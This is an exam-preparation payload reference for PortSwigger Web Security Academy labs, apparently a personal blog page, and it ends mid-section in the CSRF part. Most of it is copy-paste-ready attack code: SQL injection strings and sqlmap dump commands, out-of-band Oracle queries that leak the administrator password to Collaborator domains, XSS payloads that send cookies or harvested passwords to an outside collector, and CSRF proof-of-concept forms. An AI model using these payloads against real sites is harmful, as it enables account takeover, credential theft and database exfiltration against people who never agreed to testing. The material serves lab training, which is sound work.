---
title: "BSCP_EXAM_PREPARATION Payloads"
date: 2026-11-18
draft: false
description: "BSCP exam preparation payload reference: PortSwigger lab payloads and workflow."
tags:
  - payloads
  - web
  - exam
  - bscp
categories:
  - web
---

Payloads collected while preparing for the BSCP exam, mostly PortSwigger Web Security Academy labs.
Each topic below is a section, payload blocks are copy-paste ready, and the TODO notes mark the
topics still to be filled in.

## Topics

| # | Topic | Status |
|---|-------|--------|
| 1 | [SQL Injection](#sql-injection) | Filled |
| 2 | [Cross-Site Scripting](#cross-site-scripting) | Filled |
| 3 | [Cross-Site Request Forgery (CSRF)](#cross-site-request-forgery-csrf) | Filled |
| 4 | [Clickjacking](#clickjacking) | Filled |
| 5 | [DOM-Based Vulnerabilities](#dom-based-vulnerabilities) | Filled |
| 6 | [Cross-Origin Resource Sharing (CORS)](#cross-origin-resource-sharing-cors) | TODO |
| 7 | [XML External Entity (XXE) Injection](#xml-external-entity-xxe-injection) | TODO |
| 8 | [SSRF](#ssrf) | TODO |
| 9 | [HTTP Request Smuggling](#http-request-smuggling) | Filled |
| 10 | [OS Command Injection](#os-command-injection) | TODO |
| 11 | [Path Traversal](#path-traversal) | TODO |
| 12 | [Access Control Vulnerabilities](#access-control-vulnerabilities) | TODO |
| 13 | [Authentication](#authentication) | TODO |
| 14 | [WebSockets](#websockets) | TODO |
| 15 | [Web Cache Poisoning](#web-cache-poisoning) | TODO |
| 16 | [Insecure Deserialization](#insecure-deserialization) | TODO |
| 17 | [Information Disclosure](#information-disclosure) | TODO |
| 18 | [Business Logic Vulnerabilities](#business-logic-vulnerabilities) | TODO |
| 19 | [HTTP Host Header](#http-host-header) | TODO |
| 20 | [OAuth](#oauth) | TODO |
| 21 | [File Upload Vulnerabilities](#file-upload-vulnerabilities) | TODO |
| 22 | [JWT](#jwt) | TODO |
| 23 | [Prototype Pollution](#prototype-pollution) | TODO |
| 24 | [GraphQL API Vulnerabilities](#graphql-api-vulnerabilities) | TODO |
| 25 | [Race Conditions](#race-conditions) | TODO |
| 26 | [NoSQL Injection](#nosql-injection) | TODO |
| 27 | [API Testing](#api-testing) | TODO |
| 28 | [Web Cache Deception](#web-cache-deception) | TODO |
| 29 | [Essential Skills](#essential-skills) | TODO |

---

## SQL Injection {#sql-injection}

### Lab: SQL injection vulnerability in WHERE clause allowing retrieval of hidden data

**Payloads**

```text
' OR 1=1 -- -
```

**sqlmap**

```bash
sqlmap -u "https://0a6400080456950a80b5a3d300b3008f.web-security-academy.net/filter?category=Gifts" \
  --level=5 --risk=3 --batch --dump \
  --output-dir=/home/kali/Desktop/sql
```

### Lab: SQL injection vulnerability allowing login bypass

**Payloads**

```text
administrator'-- -
```

### Lab: SQL injection attack, querying the database type and version on Oracle

- increase numerbs till it is error

```text
' ORDER BY 1-- -
```

- oracle must be contain ** dual ** word always

```text
' UNION SELECT NULL,NULL FROM dual-- -
```

- oracle version extract

```text
' UNION SELECT NULL, banner FROM v$version-- -
```

**sqlmap**

```bash
sqlmap -u "https://0afb00b1037865de80aa122300f90061.web-security-academy.net/filter?category=Gifts" --level=5 --risk=3 --batch --dump --output-dir=/home/kali/Desktop/sql
```

### Lab: SQL injection attack, querying the database type and version on MySQL and Microsoft

- increase numerbs till it is error

```text
' ORDER BY 1-- -
```

- Mysql,Microsoft version extract

```text
' UNION SELECT @@version,NULL-- -
```

**sqlmap**

```bash
sqlmap -u "https://0a52001e04eb452480ca088000a4009d.web-security-academy.net/filter?category=Accessories" --level=5 --risk=3 --batch --dump --output-dir=/home/kali/Desktop/sql
```

### Lab: SQL injection attack, listing the database contents on non-Oracle databases

**Payloads**

```text
' Union SELECT table_name,NULL FROM information_schema.tables-- -
' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name = '<table_you_want_to_use>'-- -
' UNION SELECT <column_Gotfromabove>, <column_Gotfromabove> FROM <table_you_want_to_use>'-- -
```

**sqlmap**

```bash
sqlmap -u "https://0a8400e90426e72580ec9e1900c9002a.web-security-academy.net/filter?category=Accessories" \
  --level=5 --risk=3 --batch --dump \
  --output-dir=/home/kali/Desktop/sqlresult
```

### Lab: SQL injection attack, listing the database contents on Oracle

- Confirm both columns are string or integer

```text
' UNION SELECT 'string', 'sting' FROM dual-- -
```

- Retrieve the list of tables in the Oracle database

```text
' UNION SELECT table_name, NULL FROM all_tables-- -
```

- Oracle payload to retrieve the details of the columns in the table.

```text
' UNION SELECT column_name, NULL FROM all_tab_columns WHERE table_name = '<table_name>'-- -
```

- Oracle payload to retrieve the usernames and passwords from Users_XXX table.

```text
' UNION SELECT <column_name>, <column_name> FROM <table_name>-- -
```

**sqlmap**

```bash
sqlmap -u "https://0a7e009003e38775816c0d36008200aa.web-security-academy.net/filter?category=Accessories" \
  --level=5 --risk=3 --batch --dump \
  --output-dir=/home/kali/Desktop/sqlresult
```

### Lab: SQL injection UNION attack, determining the number of columns returned by the query

**Payloads**

```text
' ORDER By 1-- -
'UNION Select Null, Null, Null-- -
```

### Lab: SQL injection UNION attack, finding a column containing text

**Payloads**

```text
' ORDER By 1-- -
'UNION Select Null, 'string', Null-- -
```

### Lab: SQL injection UNION attack, retrieving data from other tables

**Payloads**

```text
' UNION SELECT <column_name>, <column_name> FROM <table_name>-- -
```

### Lab: SQL injection UNION attack, retrieving multiple values in a single column

- Database version check

```text
' UNION SELECT NULL,version() -- -
```

- concantenate two columns

```text
' UNION SELECT NULL, <column> || '~' || <column> FROM <table> -- -
```

**sqlmap**

```bash
sqlmap -u "https://0a600075040e6acd807e1772001d008d.web-security-academy.net/filter?category=Gifts" \
  --level=5 --risk=3 --batch --dump \
```

### Lab: Blind SQL injection with conditional responses

**Payloads**

```text
' AND '1'='1
' AND '1'='2
```

- 1=1 ture the lab will have the normal reponse

- 1=2 false the lab will have the different one from normal response

- database type check

```text
' AND SUBSTRING(@@version,1,1)='5'--        (MySQL)
' AND SUBSTRING(version(),1,1)='P'--         (PostgreSQL)
' AND SUBSTRING(@@VERSION,1,1)='M'--         (MSSQL)
' AND SUBSTR((SELECT banner FROM v$version),1,1)='O'-- (Oracle)
```

- Password Length Check

```text
' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>1)='a
```

- Password intruder clusterbomb

```text
 AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a'-- -
```

- sqlmap command step by step

**sqlmap**

```bash
sqlmap -u "https://<Target-url>" --cookie="TrackingId=xyz123*; session=<Your-Session-Cookie>" --level=5 --risk=3 --batch --dbs

sqlmap -u "https://<TARGET_HOST>/" --cookie="TrackingId=xyz123*; session=YOUR_SESSION_COOKIE" --level=5 --risk=3 --batch -D public --tables

sqlmap -u "https://<TARGET_HOST>/" --cookie="TrackingId=xyz123*; session=YOUR_SESSION_COOKIE" --level=5 --risk=3 --batch --dbs -D public -T users --dump
```

### Lab: Blind SQL injection with conditional errors

- Prove the parameter is vulnerable & database confirm shoudl be return 200

```text
' || (select '') || ' PostgreSQL / SQLite
' || (select '' from dual) || ' Oracle
' || (SELECT '') || '*  MySQL
' + (SELECT '') + ' Microsoft SQL
```

- user table exist check

```text
' || (select '' from users where rownum=1) || ' Oracle
' || (SELECT '' FROM users LIMIT 1) || ' PostgreSQL
' || (SELECT '' FROM users LIMIT 1) || '* MySQL
' + (SELECT TOP 1 '' FROM users) + ' Microsoft SQL Server
```

- username exist check 500 -> trure 200 -> false

**Oracle**

```text
' || (select '' from users where username='administrator') || '
' || (select CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users where username='administrator') || '
' || (select CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users where username='asdadfsf') || '
```

**PostgreSQL**

```text
' || (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0, 'FM999') ELSE '' END FROM users WHERE username='administrator') || '

If TO_CHAR is filtered, use:

' || (SELECT CASE WHEN (1=1) THEN (1/0)::text ELSE '' END FROM users WHERE username='administrator') || '
```

**MySQL**

```text
' || (SELECT CASE WHEN (1=1) THEN EXTRACTVALUE(1,CONCAT(0x7e,0x41)) ELSE '' END FROM users WHERE username='administrator') || '

Alternative MySQL error function:

' || (SELECT CASE WHEN (1=1) THEN UPDATEXML(1,CONCAT(0x7e,0x41),1) ELSE '' END FROM users WHERE username='administrator') || '
```

**MSSQL**

```text
' + (SELECT CASE WHEN (1=1) THEN CONVERT(VARCHAR, 1/0) ELSE '' END FROM users WHERE username='administrator') + '
```

- password length check 500 -> true 200 -> false

```text
' || (select CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE'' END FROM users where username='administrator' and LENGTH(password)>1) || '
' || (SELECT CASE WHEN (LENGTH(password)>1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator') || '
```

- password retreive 500 -> true 200 -> false

```text
' || (select CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users where username='administrator' and substr(password,1,1)='a') || '
```

**sqlmap**

```bash
sqlmap -u "https://0a8700ca0393687d802a269500d100c4.web-security-academy.net/" --cookie="TrackingId=xyz123*; session=sOjgmmJHyFbeV4ys7udWHSpwEv5LinCf" --level=5 --risk=3 --batch --dump
```

- when you know the schema & tables boost for sqlmap to retreive datas

```text
-D <schema> -T <tables> --dump
```

### Lab: Visible error-based SQL injection

- if error is visible we can make to see database version

```text
' || CAST((SELECT version()) AS INT) || ' PostgreSQL
' || CAST((SELECT banner FROM v$version WHERE ROWNUM=1) AS INT) || ' Oracle
' || CAST((SELECT @@version) AS SIGNED) || ' MySQl
' + CONVERT(INT, @@version) + ' Microsoft
```

- username check or retreived

```text
' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)-- PostgreSQL
' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT username FROM users LIMIT 1), 0x7e))#  Mysql
' AND 1=CONVERT(int,(SELECT username FROM users LIMIT 1))-- Micorsoft
' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT username FROM users WHERE ROWNUM=1))-- Oracle
' AND 1=TO_NUMBER((SELECT username FROM users WHERE ROWNUM=1))-- Oracle
```

- password leak

```text
' AND 1=CAST ((SELECT password FROM users LIMIT1) AS int)-- PostgreSQL
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT password FROM users LIMIT 1)))-- - MySQL
' AND 1=CONVERT(int,(SELECT TOP 1 password FROM users))-- MSSQL
' AND 1=UTL_INADDR.GET_HOST_ADDRESS((SELECT password FROM users WHERE ROWNUM=1))-- Oracle
```

### Lab: Blind SQL injection with time delays

- Time delay approve

```text
PostgreSQL  ' || pg_sleep(10) --
MySQL       ' AND SLEEP(10) -- -
MSSQL       '; WAITFOR DELAY '0:0:10' --
Oracle  ' || (SELECT dbms_pipe.receive_message('a',10) FROM dual) || '
```

### Lab: Blind SQL injection with time delays and information retrieval

- Confirm the user table exist in database if take times we can assume the condition is true

**Payloads**

```text
' || (SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END)::text-- PostgreSQL
' || (select case when (username='administrator") then pg_sleep(10)  else pg_sleep(-1) end from users)--  // username is exist in user table PostgreSQL
' AND IF((SELECT COUNT(*) FROM users WHERE username='administrator')=1, SLEEP(10), 0)-- - MySQL
'; IF (SELECT COUNT(*) FROM users WHERE username='administrator')=1 WAITFOR DELAY '0:0:10'-- MSSQL
' || (SELECT CASE WHEN (SELECT COUNT(*) FROM users WHERE username='administrator')=1 THEN 'a'||dbms_pipe.receive_message('a',10) ELSE NULL END FROM dual)-- Oracle
```

- Password length check

```text
' || (select case when (username='administrator' and LENGTH(password)>1) then pg_sleep(5)  else pg_sleep(-1) end from users)-- PostgreSQL
' AND IF((SELECT LENGTH(password) FROM users WHERE username='administrator')>1, SLEEP(10), 0)-- - MySQL
'; IF (SELECT LEN(password) FROM users WHERE username='administrator')>1 WAITFOR DELAY '0:0:10'-- MSSQL
' || (SELECT CASE WHEN (SELECT LENGTH(password) FROM users WHERE username='administrator')>1 THEN 'a'||dbms_pipe.receive_message('a',10) ELSE NULL END FROM dual)--
```

- Password retreive

```text
' || (select case when (username='administrator' and substr(password,1,1)='a') then pg_sleep(5)  else pg_sleep(-1) end from users)-- PostgreSQL
' AND IF((SELECT SUBSTRING(password,§1§,1) FROM users WHERE username='administrator')='a', SLEEP(10), 0)-- - MySQL
'; IF (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a' WAITFOR DELAY '0:0:10'-- MSSQL
' || (SELECT CASE WHEN (SELECT SUBSTR(password,1,1) FROM users WHERE username='administrator')='a' THEN 'a'||dbms_pipe.receive_message('a',10) ELSE NULL END FROM dual)--
```

> **Note:** Concurrent pool should be set to 1 for time delay

### Lab: Blind SQL injection with out-of-band data exfiltration

> **Note:** User scanner for instertion point to know exactly what is the database

- check for outofband is exist or not

```text
'||(select extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % ckhdv SYSTEM "http://BurpCollaborator'||'fy.com/">%ckhdv;]>'),'/l') from dual)||'
```

- check for users table exist or not

```text
'||(select extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % ckhdv SYSTEM "http://'||(select table_name from all_tables where table_name='USERS' and rownum=1)||'.8irnyspsc729cwl891s21gq990fr3hr6.oasti'||'fy.com/">%ckhdv;]>'),'/l') from dual)||'
```

- check for usernames column & password columns exist

```text
'||(select extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % ckhdv SYSTEM "http://'||(select column_name from all_tab_columns where table_name='USERS' and rownum=1)||'.8irnyspsc729cwl891s21gq990fr3hr6.oasti'||'fy.com/">%ckhdv;]>'),'/l') from dual)||'

'||(select extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % ckhdv SYSTEM "http://'||(select column_name from all_tab_columns where table_name='USERS' and column_name='PASSWORD' and rownum=1)||'.8irnyspsc729cwl891s21gq990fr3hr6.oasti'||'fy.com/">%ckhdv;]>'),'/l') from dual)||'
```

- extract username & passwords as administrator

```text
'||(select extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % ckhdv SYSTEM "http://'||(select password from users where username='administrator')||'.8irnyspsc729cwl891s21gq990fr3hr6.oasti'||'fy.com/">%ckhdv;]>'),'/l') from dual)||'
```

### Lab: SQL injection with filter bypass via XML encoding

- detection for payload injection place

```text
AND 1=1
AND 1=0
```

```text
MySQL/MSSQL: SELECT @@version

Oracle: SELECT banner FROM v$version

PostgreSQL: SELECT version()

SQLite: SELECT sqlite_version()
```

- user table exist check

```text
AND (SELECT EXISTS(SELECT 1 FROM information_schema.tables WHERE table_name='users'))=TRUE // PostgreSQL
AND (SELECT EXISTS(SELECT 1 FROM pg_tables WHERE tablename='users'))=TRUE
AND (SELECT COUNT(*) FROM information_schema.tables WHERE table_name='users')=1 // MySQL / MariaDB
AND (SELECT COUNT(*) FROM sysobjects WHERE name='users')>0  // MSSQL
AND (SELECT COUNT(*) FROM all_tables WHERE table_name='USERS')=1  // Oracle
```

- username & passwords extract

```text
<storeId><@hex_entities>1 UNION SELECT NULL <@/hex_entities></storeId> //increase NULL until return normal stocks
<storeId><@hex_entities>1 UNION SELECT username || '~' || password FROM users<@/hex_entities></storeId>
```

> **Note:** use hackvector extension -> encode -> hex entities or dec entities

> **Note:** use arithmetic expression to identify XML vuln or SQL vuln for stock check function

### Standard sqlmap Payloads for the Exam

- .txt can be get through Burp Repeater => right-click => save as filename as you want

```bash
sqlmap -r request.txt --batch --level=5 --risk=3 --dump
```

- normal usage for sqlmap with url

```bash
sqlmap -u "https://0a82009204132d3c80da6cc300c400bd.web-security-academy.net/[YOUR_VULNERABLE_ENDPOINT_HERE]" --cookie="[YOUR_COOKIES_HERE]" --batch --level 5 --risk 3 --dump
```

---

## Cross-Site Scripting {#cross-site-scripting}

### Lab: Reflected XSS into HTML context with nothing encoded

**Payloads**

```html
<script>alert(window.origin)</script>
```

Exam payload:

```html
<script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script>
```

- Nothing encoded - plain `<script>` works; swap `alert` for the `document.location` stealer whenever you want the cookie.

### Lab: Stored XSS into HTML context with nothing encoded

**Payloads**

```html
<script>alert(window.origin)</script>
```

Exam payload:

```html
<img src="1" onerror="window.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie">
```

- Runs for every viewer; post in a comment, deliver to the victim, poll Collaborator.

### Lab: DOM XSS in document.write sink using source location.search

**Payloads**

```html
"><script>alert(window.origin)</script>
```

Exam payload:

```html
"><script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script>
```

- Input lands inside the `img src` attribute in `document.write` - close the attribute and tag with `">`.

### Lab: DOM XSS in innerHTML sink using source location.search

**Payloads**

```html
<img src=1 onerror=alert(window.origin)>
```

Exam payload:

```html
<img src=1 onerror="window.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie">
```

- `innerHTML` never executes `<script>` - always use an event handler such as `onerror`.

### Lab: DOM XSS in jQuery anchor href attribute sink using location.search source

**Payloads**

```javascript
javascript:alert(document.cookie)
```

Exam payload:

```javascript
javascript:document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie
```

- Fires when the victim clicks the back link - `href` is fully attacker-controlled.

### Lab: DOM XSS in jQuery selector sink using a hashchange event

**Payloads**

```html
<iframe src="https://TARGET.net/#" onload="this.src+='<img src=1 onerror=print(window.origin)>'"></iframe>
```

Exam payload:

```html
<iframe src="https://TARGET.net/#" onload="document.location='https://YOUR-COLLABORATOR.oastify.com/?cookies='+document.cookie">
```

- The hash must change *after* page load, so the iframe's `onload` appends the payload.

### Lab: Reflected XSS into attribute with angle brackets HTML-encoded

**Payloads**

```text
"onmouseover="alert(window.origin)"
```

Exam payload:

```text
" autofocus onfocus="fetch('https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie)" x="
```

- Angle brackets are encoded - break out of the `value` attribute with an event handler; `autofocus` needs no click.

### Lab: Stored XSS into anchor href attribute with double quotes HTML-encoded

**Payloads**

```javascript
javascript:alert(window.origin)
```

Exam payload:

```javascript
javascript:document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie
```

- `"` is encoded so you cannot break out of the `href` - use the `javascript:` pseudo-protocol instead.

### Lab: Reflected XSS into a JavaScript string with angle brackets HTML encoded

**Payloads**

```text
';alert(1);//
```

Exam payload:

```text
';fetch('https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie);//
```

- `'` is untouched - close the string, run code, `//` out the rest of the line.

### Lab: DOM XSS in document.write sink using source location.search inside a select element

**Payloads**

```html
gadak</select><img src=1 onerror=alert(window.origin)>
```

Exam payload:

```html
"></select><img src=x onerror=this.src='https://YOUR-COLLABORATOR.oastify.com/?'+document.cookie;>
```

- Value is written raw inside `<option selected>` - close `</select>` first, then inject.

### Lab: DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded

**Payloads**

```javascript
{{$on.constructor('alert(window.origin)')()}}
```

Exam payload:

```javascript
{{$on.constructor('document.location="https://YOUR-COLLABORATOR.oastify.com?c="+document.cookie')()}}
```

- `ng-app` + reflection = client-side template injection; `$on.constructor` is the `Function` constructor, no brackets needed.

### Lab: Reflected DOM XSS

**Payloads**

```text
asd\"};alert(window.origin);//
```

Exam payload:

```text
\"-fetch('https://YOUR-COLLABORATOR.oastify.com?c='+btoa(document.cookie))}//
```

Encoded (repo - base64 payload when the WAF filters the keywords):

```text
\"-eval(atob('BASE64_OF_FETCH_PAYLOAD'))}//
```

- Response text goes into `eval` - supply your own `\` so the app's escape is neutralized; base64-encode the stealer to dodge keyword filters.

### Lab: Stored DOM XSS

**Payloads**

```html
<><img src=1 onerror=alert(window.origin)>
```

Exam payload:

```html
<><img src=1 onerror="window.location='http://YOUR-COLLABORATOR.oastify.com/c='+document.cookie">
```

- `escapeHTML` replaces only the *first* `<` and `>` - lead with a dummy `<>` pair.

### Lab: Reflected XSS into HTML context with most tags and attributes blocked

**Payloads**

```html
<iframe src="https://TARGET.net/?search=%22%3E%3Cbody+onresize%3Dprint()%3E" onload=this.style.width='100px'></iframe>
```

Exam payload:

```html
<iframe src="https://TARGET.net/?search=%22%3E%3Cbody%20onresize=fetch('https://YOUR-COLLABORATOR.oastify.com/?c='%2Bdocument.cookie)%3E" onload=this.style.width='100px'></iframe>
```

- Brute the allowed tags/events with Intruder + cheat sheet (look for 200), then deliver via iframe `onload` resize.

### Lab: Reflected XSS into HTML context with all tags blocked except custom ones

**Payloads**

```html
<xss onfocus=console.log("hello") autofocus tabindex=1>
```

Exam payload:

```text
<xss id=x onfocus=document.location="http://YOUR-COLLABORATOR.oastify.com/?c="+document.cookie tabindex=1>#x
```

Encoded for URL / `location=` delivery (repo):

```html
<script>
location = 'https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cxss+id%3Dx+onfocus%3Ddocument.location%3D%27https%3A%2F%2FYOUR-COLLABORATOR.oastify.com%2F%3Fc%3D%27%2Bdocument.cookie+tabindex%3D1%3E#x';
</script>
```

- WAF blocks known tags but not a made-up `<xss>` tag; needs focus - `autofocus`/`#x` gives it.

### Lab: Reflected XSS with some SVG markup allowed

**Payloads**

```html
<svg><animatetransform onbegin=alert(window.origin) attributeName=transform>
```

Exam payload:

```html
<svg><animatetransform onbegin=document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie;>
```

Encoded (repo):

```text
%3Csvg%3E%3Canimatetransform%20onbegin%3Ddocument.location%3D%27https%3A%2F%2FYOUR-COLLABORATOR.oastify.com%2F%3Fcookies%3D%27%2Bdocument.cookie%3B%3E
```

- `onbegin` fires when the SVG animation starts - no user interaction needed.

### Lab: Reflected XSS in canonical link tag

**Payloads**

```text
/?randome=test'%09onclick='alert(window.origin)'%09accesskey='x'
```

Exam payload:

```text
'accesskey='x'onclick='alert(1)
```

- `%09` (tab) separates attributes; the victim must press Alt+Shift+X - the compressed repo form is the shortest.

### Lab: Reflected XSS into a JavaScript string with single quote and backslash escaped

**Payloads**

```html
</script><script>alert(window.origin)</script>
```

Exam payload:

```html
</script><script>document.location="http://YOUR-COLLABORATOR.oastify.com/?c="+document.cookie</script>
```

- Input is raw in the script context - close the block and open a new one.

### Lab: Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped

**Payloads**

```text
test\';alert(1);//
```

Exam payload:

```text
\';document.location=`http://YOUR-COLLABORATOR.oastify.com/?c=`+document.cookie;//
```

- The app escapes `'` with `\` - supply your own `\` first; backticks keep the cookie payload valid.

### Lab: Stored XSS into onclick event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped

**Payloads**

```text
http://foo?&apos;-alert(1)-&apos;
```

Exam payload:

```text
http://foo?&apos;-fetch('https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie)-&apos;
```

- Browser decodes `&apos;` to `'` *after* the app's escaping - fires when the author's name is clicked.

### Lab: Reflected XSS into a template literal with angle brackets, single and double quotes, backslash and backticks Unicode-escaped

**Payloads**

```javascript
${alert(window.origin)}
```

Exam payload:

```javascript
${document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie}
```

Encoded (repo - ASCII values when quotes/backticks are Unicode-escaped):

```javascript
${fetch(String.fromCharCode(0x68,0x74,0x74,0x70,0x73,0x3a,0x2f,0x2f,0x59,0x4f,0x55,0x52,0x2d,0x43,0x4f,0x4c,0x4c,0x41,0x42,0x2e,0x6f,0x61,0x73,0x74,0x69,0x66,0x79,0x2e,0x63,0x6f,0x6d,0x2f,0x3f,0x63,0x3d) + document.cookie)}
```

- `${...}` is evaluated at string creation - quotes and backticks are escaped but `$`, `{`, `}` are not; the char-code string spells `https://YOUR-COLLAB.oastify.com/?c=`.

### Lab: Exploiting cross-site scripting to steal cookies

**Payloads**

```html
<script>
fetch('https://YOUR-COLLABORATOR.oastify.com', {
    method: 'POST',
    body: document.cookie,
    mode: 'no-cors'
});
</script>
```

Exam payload:

```html
<img src="1" onerror="window.location='https://YOUR-COLLABORATOR.oastify.com/cookie='+document.cookie">
```

- POST + `no-cors` is the official/repo solution; replace your session cookie with the stolen one to impersonate. `HttpOnly` kills `document.cookie` - check DevTools first.

### Lab: Exploiting cross-site scripting to capture passwords

**Payloads**

```html
<input name=username id=username>
<input type=password name=password onchange="if(this.value.length)fetch('https://YOUR-COLLABORATOR.oastify.com',{
method:'POST',
mode: 'no-cors',
body:username.value+':'+this.value
});">
```

Exam payload (add `autocomplete` if the manager does not auto-fill):

```html
<input name="username" id="username" autocomplete="username">
<input type="password" id="password" name="password" autocomplete="password" onchange="if(this.value.length)fetch('https://YOUR-COLLABORATOR.oastify.com',{
method:'POST',
mode: 'no-cors',
body:username.value+':'+this.value
});">
```

- Victim's password manager fills the fake inputs, `onchange` sends `username:password` - works even with `HttpOnly` cookies because you harvest credentials, not cookies.

### Lab: Exploiting XSS to bypass CSRF defenses

**Payloads**

```html
<script>
var req = new XMLHttpRequest();
req.onload = function () {
    var doc = new DOMParser().parseFromString(this.responseText, 'text/html');
    var input = doc.querySelector('input[name="csrf"]');
    if (!input) return;
    var token = input.value;
    var body = 'csrf=' + encodeURIComponent(token) + '&email=' + encodeURIComponent('pwned@evil.com');
    var change = new XMLHttpRequest();
    change.open('POST', '/my-account/change-email', true);
    change.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
    change.send(body);
};
req.open('GET', '/my-account', true);
req.send();
</script>
```

Exam payload (repo regex variant - most compact, no DOMParser):

```html
<script>
var req = new XMLHttpRequest();
req.onload = handleResponse;
req.open('get','/my-account',true);
req.send();
function handleResponse() {
var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
var changeReq = new XMLHttpRequest();
changeReq.open('post', '/my-account/change-email', true);
changeReq.send('csrf='+token+'&email=attacker@evil.com');
}
</script>
```

- XSS gives two-way access: `GET /my-account` as the victim (cookie rides along), read the hidden token, `POST change-email`. Exam chain: change victim's email to yours -> forgot-password -> login.

### Lab: Reflected XSS protected by very strict CSP, with dangling markup attack

**Payloads**

```text
/my-account?email=hacker@evil-user.net"><button class="button" type="submit">Click me</button><base target="
```

Encoded (this is the form you paste into the URL or a `location=` delivery, raw `"` would break the request):

```text
/my-account?email=hacker@evil-user.net%22%3E%3Cbutton%20class=%22button%22%20type=%22submit%22%3EClick%20me%3C/button%3E%3Cbase%20target=%22
```

Exam payload (official - `formaction` sends the form straight to your exploit server):

```text
/my-account?email=foo@bar"><button formaction="https://exploit-YOUR-EXPLOIT-SERVER-ID.exploit-server.net/exploit">Click me</button>
```

- Strict CSP = injected scripts never fire -> exfiltrate with HTML only. `">` breaks out of the reflected attribute, the injected button sits in the same form as the hidden `csrf` input, the victim's click POSTs the token to your exploit server. Success = access log shows `csrf=<token>`. Re-deliver if the victim has not clicked.

## Cross-Site Request Forgery (CSRF) {#cross-site-request-forgery-csrf}

Payloads collected from PortSwigger Web Security Academy CSRF labs. Each lab below includes the verified payload from the blog write-up.

### Lab: CSRF vulnerability with no defenses

**Payloads**

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="attacker&#64;ca" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

- No CSRF token, no SameSite restrictions. Auto-submitting form changes the victim's email.

---

### Lab: CSRF where token validation depends on request method

**Payloads**

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="GET">
      <input type="hidden" name="email" value="admin&#64;ca" />
      <input type="hidden" name="csrf" value="hZIsJOKybE1uy7cVn1ww5ffq230jolIZ" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

- Token only checked on POST. Switch method to GET to bypass token validation.

---

### Lab: CSRF where token validation depends on token being present

**Payloads**

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="admin&#64;ca" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

- Token validated only when present. Remove the `csrf` field entirely and keep POST method.

---

### Lab: CSRF where token is not tied to user session

**Payloads**

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="test1&#64;ca" />
      <input type="hidden" name="csrf" value="RodDRRghYoefNJCAmlKgl50M9yI7SvdL" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

- Token not tied to session. Use your own valid token (fetch fresh one — tokens are single-use).

---

### Lab: CSRF where token is tied to non-session cookie

**Payloads**

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="attacker&#64;ca" />
      <input type="hidden" name="csrf" value="ESyCqvxztaNhn87RVQitrKgRIdXFpiYN" />
      <input type="submit" value="Submit request" />
    </form>
    <img src="https://YOUR-LAB-ID.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrfKey=LGx16mAbBStAUieKAcRmXIoHJie7ZnSd%3b%20SameSite=None" onerror="document.forms[0].submit()">
